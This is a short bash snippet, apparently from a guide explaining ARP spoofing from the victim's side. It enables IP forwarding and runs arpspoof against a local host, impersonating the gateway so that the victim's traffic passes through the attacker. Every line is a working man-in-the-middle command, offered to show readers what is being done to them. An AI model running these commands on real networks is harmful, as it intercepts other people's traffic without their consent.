#!/usr/bin/env bash
# Attacker's machine (this is what they're running against you)
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i wlan0 -t 192.168.1.50 192.168.1.1
# Your machine now sends all traffic through the attacker
